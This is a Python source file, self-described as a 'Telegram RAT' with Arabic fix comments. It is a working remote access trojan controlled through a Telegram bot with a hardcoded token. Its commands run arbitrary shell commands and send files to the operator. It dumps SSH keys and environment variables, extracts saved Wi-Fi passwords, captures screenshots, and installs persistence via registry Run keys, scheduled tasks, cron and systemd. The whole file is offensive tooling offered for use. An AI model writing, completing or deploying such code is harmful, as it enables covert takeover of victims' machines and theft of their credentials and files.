# ═══════════════════════════════════════════════════════════════
#  Telegram RAT — Windows-first, Linux-compatible
#  Fixed: auth, send, human_bytes, ip, net, screenshot, watch,
#         bg, persist, frozen-mode path, signals, shell quoting,
#         Windows-specific commands
# ═══════════════════════════════════════════════════════════════

import os
import sys
import subprocess
import socket
import signal
import threading
import time
import platform
import tempfile
import shlex
from pathlib import Path
from datetime import datetime
from typing import Optional

IS_WINDOWS = platform.system() == "Windows"

try:
    import psutil
    from telebot import TeleBot
    from telebot import apihelper as apihelper
except ImportError:
    print("جاري تثبيت المكتبات المطلوبة...")
    subprocess.check_call([sys.executable, "-m", "pip", "install",
                           "psutil", "pyTelegramBotAPI"])
    import psutil
    from telebot import TeleBot
    from telebot import apihelper as apihelper

# ─────────────────────────── config ───────────────────────────
API_TOKEN    = '9001801303:AAE3FyVshkXsvggZgQJBAO3dHrrQrq8W6iM'
AUTHORIZED_ID = 7454474616   # None = أي شخص، أو ضع chat.id رقمياً
SHELL_TIMEOUT = 60
MAX_MSG       = 3900
TMP           = Path(tempfile.gettempdir())
UPLOAD_DIR    = TMP / 'bot_uploads'
UPLOAD_DIR.mkdir(exist_ok=True)

bot = TeleBot(API_TOKEN, parse_mode=None)

# ─────────────────────── session state ────────────────────────
class Session:
    cwd:          Path                    = Path.home()
    shell_proc:   Optional[subprocess.Popen] = None
    watch_thread: Optional[threading.Thread] = None
    watch_active: bool                    = False

S = Session()

# ══════════════════════════════════════════════════════════════
#  إصلاح #10 — resolve_script_path
#  في frozen mode يُعيد sys.executable، وإلا __file__ المحلول
# ══════════════════════════════════════════════════════════════
def resolve_script_path() -> Path:
    if getattr(sys, 'frozen', False):
        return Path(sys.executable).resolve()
    return Path(__file__).resolve()

# ─────────────────────────── auth ─────────────────────────────
# إصلاح #1 — كانت return الثانية ميتة؛ الآن المقارنة صحيحة
def auth(message) -> bool:
    if AUTHORIZED_ID is None:
        return True
    return message.chat.id == AUTHORIZED_ID

# ─────────────────────── helpers ──────────────────────────────
def send(cid, text: str, **kw):
    chunks = [text[i:i+MAX_MSG] for i in range(0, len(text), MAX_MSG)]
    for chunk in chunks or ['(empty)']:
        # إصلاح #2 — except كانت على مستوى for، الآن داخل الحلقة
        try:
            bot.send_message(cid, chunk, **kw)
        except apihelper.ApiTelegramException:
            try:
                bot.send_message(cid, chunk)
            except Exception:
                pass

def shell_quote(path: str) -> str:
    """إصلاح #12 — اقتباس آمن للمسارات حسب النظام"""
    if IS_WINDOWS:
        # cmd.exe: أحط المسار بعلامات تنصيص مزدوجة
        return f'"{path}"'
    return shlex.quote(path)

def run(cmd, cwd: Path = None, timeout: int = SHELL_TIMEOUT) -> str:
    """تشغيل أمر shell — يقبل str أو list"""
    try:
        result = subprocess.run(
            cmd,
            shell=isinstance(cmd, str),
            capture_output=True,
            text=True,
            timeout=timeout,
            cwd=str(cwd or S.cwd),
            errors='replace'
        )
        return (result.stdout + result.stderr).strip() or '(no output)'
    except subprocess.TimeoutExpired:
        return f'[timeout after {timeout}s]'
    except Exception as e:
        return f'[error] {e}'

# إصلاح #3 — return الثاني كان داخل الحلقة فكان يُرجع دائماً PB
def human_bytes(n: int) -> str:
    for unit in ('B', 'KB', 'MB', 'GB', 'TB'):
        if n < 1024:
            return f'{n:.1f} {unit}'
        n /= 1024
    return f'{n:.1f} PB'   # ← خارج الحلقة الآن

def now() -> str:
    return datetime.now().strftime('%Y-%m-%d %H:%M:%S')

# ─────────────────────────── help ─────────────────────────────
HELP = """\
SYSTEM
 /ip — network interfaces
 /sys — cpu / ram / disk / uptime
 /procs — top 15 processes by cpu
 /env — environment variables

SHELL
 /sh <cmd> — run command in current dir
 /cd <dir> — change working directory
 /pwd — print working directory
 /bg <cmd> — run command in background

FILES
 /ls [dir] — list directory
 /cat <file> — read file contents
 /download <f> — send file to telegram
 (send any file) — saves to bot_uploads/

RECON
 /net — open ports + connections
 /users — logged-in users + history
 /crons — crontabs (Linux)
 /ssh_keys — dump ~/.ssh/

WATCH
 /watch <cmd> <secs> — repeat command every N secs
 /unwatch — stop watcher

WINDOWS
 /tasklist — running processes (Windows)
 /services — services list (Windows)
 /wifi — saved wifi profiles (Windows)
 /startup — startup registry entries (Windows)

CONTROL
 /screenshot — capture screen
 /kill <pid> — kill process by PID
 /persist — install persistence (registry/cron/systemd)
 /exit — kill bot process
"""

# ─────────────────────────── commands ─────────────────────────
@bot.message_handler(commands=['start', 'help'])
def cmd_help(m):
    if not auth(m): return
    send(m.chat.id, HELP)

# إصلاح #4 — كانت send() تُستدعى داخل الحلقة لكل عنوان IP
@bot.message_handler(commands=['ip'])
def cmd_ip(m):
    if not auth(m): return
    lines = []
    public = run('curl -s --max-time 5 https://api.ipify.org')
    lines.append(f'public:  {public}')
    for iface, addrs in psutil.net_if_addrs().items():
        for a in addrs:
            if a.family == socket.AF_INET:
                lines.append(f'{iface:12} {a.address}')
    send(m.chat.id, '\n'.join(lines))   # ← إرسال مرة واحدة

@bot.message_handler(commands=['sys'])
def cmd_sys(m):
    if not auth(m): return
    cpu_freq = psutil.cpu_freq()
    ram  = psutil.virtual_memory()
    swap = psutil.swap_memory()
    disk = psutil.disk_usage('/')
    boot   = datetime.fromtimestamp(psutil.boot_time())
    uptime = datetime.now() - boot
    text = (
        f"host:  {socket.gethostname()} ({platform.system()} {platform.release()})\n"
        f"uptime:{str(uptime).split('.')[0]}\n"
        f"cpu:   {psutil.cpu_percent(1)}% "
        f"{psutil.cpu_count()} cores "
        f"{cpu_freq.current:.0f} MHz\n"
        f"ram:   {ram.percent}% "
        f"{human_bytes(ram.used)} / {human_bytes(ram.total)}\n"
        f"swap:  {swap.percent}% "
        f"{human_bytes(swap.used)} / {human_bytes(swap.total)}\n"
        f"disk:  {disk.percent}% "
        f"{human_bytes(disk.used)} / {human_bytes(disk.total)}\n"
        f"time:  {now()}"
    )
    send(m.chat.id, text)

@bot.message_handler(commands=['procs'])
def cmd_procs(m):
    if not auth(m): return
    rows = []
    for p in sorted(
        psutil.process_iter(['pid', 'name', 'cpu_percent',
                             'memory_percent', 'username']),
        key=lambda x: x.info['cpu_percent'] or 0, reverse=True
    )[:15]:
        i = p.info
        rows.append(
            f"{i['pid']:>6} {i['cpu_percent']:5.1f}% "
            f"{i['memory_percent']:5.1f}% "
            f"{(i['username'] or '')[:10]:10} {i['name']}"
        )
    send(m.chat.id, ' PID   CPU   MEM  USER       NAME\n' + '\n'.join(rows))

@bot.message_handler(commands=['env'])
def cmd_env(m):
    if not auth(m): return
    out = '\n'.join(f'{k}={v}' for k, v in sorted(os.environ.items()))
    send(m.chat.id, out)

# إصلاح #7 — split(maxsplit=1) يُمرر الأمر كاملاً كما هو
@bot.message_handler(commands=['sh'])
def cmd_sh(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        return send(m.chat.id, 'usage: /sh <command>')
    cmd = parts[1]
    out = run(cmd)
    send(m.chat.id, f'[{S.cwd}]$ {cmd}\n\n{out}')

@bot.message_handler(commands=['cd'])
def cmd_cd(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    target = Path(parts[1]).expanduser() if len(parts) > 1 else Path.home()
    if not target.is_absolute():
        target = S.cwd / target
    target = target.resolve()
    if target.is_dir():
        S.cwd = target
        send(m.chat.id, str(S.cwd))
    else:
        send(m.chat.id, f'not a directory: {target}')

@bot.message_handler(commands=['pwd'])
def cmd_pwd(m):
    if not auth(m): return
    send(m.chat.id, str(S.cwd))

# إصلاح #7 + #8 — split(maxsplit=1) والإزاحة الصحيحة لـ Thread
@bot.message_handler(commands=['bg'])
def cmd_bg(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        return send(m.chat.id, 'usage: /bg <command>')
    cmd = parts[1]

    # إصلاح #8 — Thread.start() كانت داخل def _run بالخطأ
    def _run():
        result = run(cmd, timeout=3600)
        send(m.chat.id, f'[bg done] {cmd}\n\n{result}')

    threading.Thread(target=_run, daemon=True).start()   # ← خارج _run
    send(m.chat.id, f'[bg started] {cmd}')

@bot.message_handler(commands=['ls'])
def cmd_ls(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    target = Path(parts[1]).expanduser() if len(parts) > 1 else S.cwd
    if not target.is_absolute():
        target = S.cwd / target
    if IS_WINDOWS:
        out = run(f'dir {shell_quote(str(target))}')
    else:
        out = run(f'ls -lah {shell_quote(str(target))}')
    send(m.chat.id, out)

@bot.message_handler(commands=['cat'])
def cmd_cat(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        return send(m.chat.id, 'usage: /cat <file>')
    p = Path(parts[1]).expanduser()
    if not p.is_absolute():
        p = S.cwd / p
    try:
        content = p.read_text(errors='replace')
        send(m.chat.id, content or '(empty file)')
    except Exception as e:
        send(m.chat.id, str(e))

@bot.message_handler(commands=['download'])
def cmd_download(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        return send(m.chat.id, 'usage: /download <file>')
    p = Path(parts[1]).expanduser()
    if not p.is_absolute():
        p = S.cwd / p
    if not p.is_file():
        return send(m.chat.id, f'not found: {p}')
    try:
        with open(p, 'rb') as f:
            bot.send_document(m.chat.id, f, visible_file_name=p.name)
    except Exception as e:
        send(m.chat.id, str(e))

@bot.message_handler(content_types=['document'])
def receive_file(m):
    if not auth(m): return
    file_info = bot.get_file(m.document.file_id)
    data = bot.download_file(file_info.file_path)
    dest = UPLOAD_DIR / m.document.file_name
    dest.write_bytes(data)
    send(m.chat.id, f'saved → {dest}')

# إصلاح #5 — send() كانت داخل الحلقة؛ الآن تُجمع النتائج أولاً
@bot.message_handler(commands=['net'])
def cmd_net(m):
    if not auth(m): return
    conns = psutil.net_connections(kind='inet')
    rows = []
    for c in conns:
        if c.status == 'LISTEN' or c.raddr:
            la = f'{c.laddr.ip}:{c.laddr.port}' if c.laddr else '-'
            ra = f'{c.raddr.ip}:{c.raddr.port}' if c.raddr else '-'
            rows.append(
                f'{c.type.name:4} {la:25} {ra:25} '
                f'{c.status:12} {c.pid or ""}'
            )
    send(m.chat.id, '\n'.join(rows) or 'no connections')   # ← مرة واحدة

@bot.message_handler(commands=['users'])
def cmd_users(m):
    if not auth(m): return
    if IS_WINDOWS:
        out = run('query user 2>nul')
    else:
        out = run('who; echo "---"; last -n 20')
    send(m.chat.id, out)

@bot.message_handler(commands=['crons'])
def cmd_crons(m):
    if not auth(m): return
    if IS_WINDOWS:
        return send(m.chat.id, 'crontab غير متاح على Windows — استخدم /startup')
    out = run('crontab -l 2>/dev/null; ls /etc/cron* 2>/dev/null')
    send(m.chat.id, out or 'nothing found')

@bot.message_handler(commands=['ssh_keys'])
def cmd_ssh_keys(m):
    if not auth(m): return
    ssh_dir = Path.home() / '.ssh'
    if not ssh_dir.exists():
        return send(m.chat.id, '~/.ssh not found')
    for f in ssh_dir.iterdir():
        try:
            content = f.read_text(errors='replace')
            send(m.chat.id, f'=== {f.name} ===\n{content}')
        except Exception:
            pass

# إصلاح #7 — آخر token هو الفاصل الزمني، الباقي هو الأمر
@bot.message_handler(commands=['watch'])
def cmd_watch(m):
    if not auth(m): return
    tokens = m.text.split()
    if len(tokens) < 3:
        return send(m.chat.id, 'usage: /watch <cmd> <seconds>')
    try:
        interval = int(tokens[-1])
    except ValueError:
        return send(m.chat.id, 'الفاصل الزمني يجب أن يكون رقماً صحيحاً')
    # الأمر = كل شيء بين /watch والرقم الأخير
    cmd = ' '.join(tokens[1:-1])
    if not cmd:
        return send(m.chat.id, 'usage: /watch <cmd> <seconds>')

    S.watch_active = True

    def _loop():
        while S.watch_active:
            out = run(cmd)
            send(m.chat.id, f'[watch {now()}]\n{out}')
            time.sleep(interval)

    if S.watch_thread and S.watch_thread.is_alive():
        S.watch_active = False
        time.sleep(0.3)

    S.watch_active = True
    S.watch_thread = threading.Thread(target=_loop, daemon=True)
    S.watch_thread.start()
    send(m.chat.id, f'watching: {cmd} every {interval}s')

@bot.message_handler(commands=['unwatch'])
def cmd_unwatch(m):
    if not auth(m): return
    S.watch_active = False
    send(m.chat.id, 'watcher stopped')

# إصلاح #6 — منطق for/else كان خاطئاً؛ الآن يتحقق من الملف فور تشغيل كل أمر
@bot.message_handler(commands=['screenshot'])
def cmd_screenshot(m):
    if not auth(m): return
    img = TMP / 'sc.png'
    if img.exists():
        img.unlink()

    if IS_WINDOWS:
        # Windows: استخدم PowerShell لالتقاط الشاشة
        ps_cmd = (
            'Add-Type -AssemblyName System.Windows.Forms;'
            '$s=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds;'
            '$b=New-Object System.Drawing.Bitmap $s.Width,$s.Height;'
            '$g=[System.Drawing.Graphics]::FromImage($b);'
            f'$g.CopyFromScreen(0,0,0,0,$s.Size);$b.Save("{img}")'
        )
        run(f'powershell -Command "{ps_cmd}"', timeout=15)
    else:
        cmds = [
            f'scrot -z {shell_quote(str(img))}',
            f'import -window root {shell_quote(str(img))}',
            f'gnome-screenshot -f {shell_quote(str(img))}',
            f'xwd -root -silent | convert xwd:- {shell_quote(str(img))}',
        ]
        for c in cmds:
            run(c, timeout=10)
            if img.exists():
                break   # ← يوجد الملف، لا داعي لمحاولة أخرى

    if img.exists():
        try:
            with open(img, 'rb') as f:
                bot.send_photo(m.chat.id, f, caption=now())
            img.unlink()
        except Exception as e:
            send(m.chat.id, f'[screenshot error] {e}')
    else:
        send(m.chat.id, 'screenshot failed')

@bot.message_handler(commands=['kill'])
def cmd_kill(m):
    if not auth(m): return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        return send(m.chat.id, 'usage: /kill <pid>')
    try:
        pid = int(parts[1])
        if IS_WINDOWS:
            run(f'taskkill /F /PID {pid}')
        else:
            os.kill(pid, signal.SIGKILL)
        send(m.chat.id, f'killed {pid}')
    except Exception as e:
        send(m.chat.id, str(e))

# ══════════════════════════════════════════════════════════════
#  إصلاح #9 — persist: crontab آمن، systemctl daemon-reload،
#  User= وWorkingDirectory= في وحدة systemd، بديل Windows
# ══════════════════════════════════════════════════════════════
@bot.message_handler(commands=['persist'])
def cmd_persist(m):
    if not auth(m): return
    script = resolve_script_path()   # إصلاح #10
    results = []

    if IS_WINDOWS:
        # ── Windows: Registry Run key ──────────────────────────
        reg_cmd = (
            f'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run '
            f'/v TelegramBot /t REG_SZ '
            f'/d "{sys.executable} {script}" /f'
        )
        out = run(reg_cmd)
        results.append(f'registry run key: {out}')

        # ── Windows: Task Scheduler (بديل أقوى) ───────────────
        task_cmd = (
            f'schtasks /create /tn TelegramBot /tr '
            f'"{sys.executable} {script}" '
            f'/sc onlogon /rl highest /f'
        )
        out = run(task_cmd)
        results.append(f'task scheduler: {out}')

    else:
        # ── Linux: crontab بملف مؤقت بدل echo المعطوب ─────────
        cron_line = f'@reboot {sys.executable} {script}\n'
        existing = subprocess.run(
            'crontab -l 2>/dev/null',
            shell=True, capture_output=True, text=True
        ).stdout

        if cron_line not in existing:
            with tempfile.NamedTemporaryFile(mode='w', suffix='.cron',
                                            delete=False) as tf:
                tf.write(existing + cron_line)
                tf_path = tf.name
            run(f'crontab {shell_quote(tf_path)}')
            os.unlink(tf_path)
            results.append('cron: installed')
        else:
            results.append('cron: already present')

        # ── Linux: systemd (فقط إذا كان root) ─────────────────
        if os.geteuid() == 0:
            unit_path = Path('/etc/systemd/system/telegrambot.service')
            unit = (
                '[Unit]\n'
                'Description=Telegram Bot\n\n'
                '[Service]\n'
                f'ExecStart={sys.executable} {script}\n'
                f'WorkingDirectory={script.parent}\n'
                f'User={os.environ.get("SUDO_USER", "root")}\n'
                'Restart=always\n'
                'RestartSec=5\n\n'
                '[Install]\n'
                'WantedBy=multi-user.target\n'
            )
            unit_path.write_text(unit)
            # إصلاح #9 — daemon-reload وليس daemon_reload
            run('systemctl daemon-reload && systemctl enable telegrambot --now')
            results.append('systemd: installed and enabled')
        else:
            results.append('systemd: skipped (not root)')

    send(m.chat.id, '\n'.join(results))

# ══════════════════════════════════════════════════════════════
#  إصلاح #13 — أوامر Windows-specific
# ══════════════════════════════════════════════════════════════
@bot.message_handler(commands=['tasklist'])
def cmd_tasklist(m):
    if not auth(m): return
    if not IS_WINDOWS:
        return send(m.chat.id, 'هذا الأمر لـ Windows فقط — استخدم /procs')
    out = run('tasklist /v /fo csv', timeout=20)
    send(m.chat.id, out)

@bot.message_handler(commands=['services'])
def cmd_services(m):
    if not auth(m): return
    if IS_WINDOWS:
        out = run('sc query state= all', timeout=20)
    else:
        out = run('systemctl list-units --type=service --no-pager', timeout=20)
    send(m.chat.id, out)

@bot.message_handler(commands=['wifi'])
def cmd_wifi(m):
    if not auth(m): return
    if not IS_WINDOWS:
        return send(m.chat.id, 'هذا الأمر لـ Windows فقط')
    # قائمة الملفات الشخصية ثم كلمات مرور كل واحدة
    profiles_raw = run('netsh wlan show profiles', timeout=15)
    send(m.chat.id, profiles_raw)
    # استخراج كلمات المرور
    passwords = run(
        'for /f "tokens=2 delims=:" %i in '
        '(\'netsh wlan show profiles ^| find "Profile"\') '
        'do netsh wlan show profile name=%i key=clear 2>nul | find "Key Content"',
        timeout=30
    )
    send(m.chat.id, passwords or '(لا توجد كلمات مرور محفوظة أو تحتاج صلاحيات)')

@bot.message_handler(commands=['startup'])
def cmd_startup(m):
    if not auth(m): return
    if not IS_WINDOWS:
        return send(m.chat.id, 'هذا الأمر لـ Windows فقط')
    out = run(
        'reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run & '
        'reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run',
        timeout=15
    )
    send(m.chat.id, out)

@bot.message_handler(commands=['exit'])
def cmd_exit(m):
    if not auth(m): return
    send(m.chat.id, 'shutting down.')
    os._exit(0)

@bot.message_handler(func=lambda m: True)
def fallback(m):
    if not auth(m): return
    send(m.chat.id, 'unknown command. /help')

# ══════════════════════════════════════════════════════════════
#  إصلاح #11 — معالج إشارات وإعادة اتصال عند سقوط الشبكة
# ══════════════════════════════════════════════════════════════
def _shutdown(signum, frame):
    print(f'\n[{now()}] received signal {signum} — shutting down')
    os._exit(0)

if __name__ == '__main__':
    # تسجيل إشارات الإغلاق النظيف
    signal.signal(signal.SIGINT, _shutdown)
    if not IS_WINDOWS:
        signal.signal(signal.SIGTERM, _shutdown)

    print(f'[{now()}] bot online — {socket.gethostname()} '
          f'({platform.system()})')

    # إعادة الاتصال التلقائي عند سقوط الشبكة
    while True:
        try:
            bot.infinity_polling(timeout=20, long_polling_timeout=15)
        except Exception as e:
            print(f'[{now()}] polling error: {e} — reconnecting in 10s')
            time.sleep(10)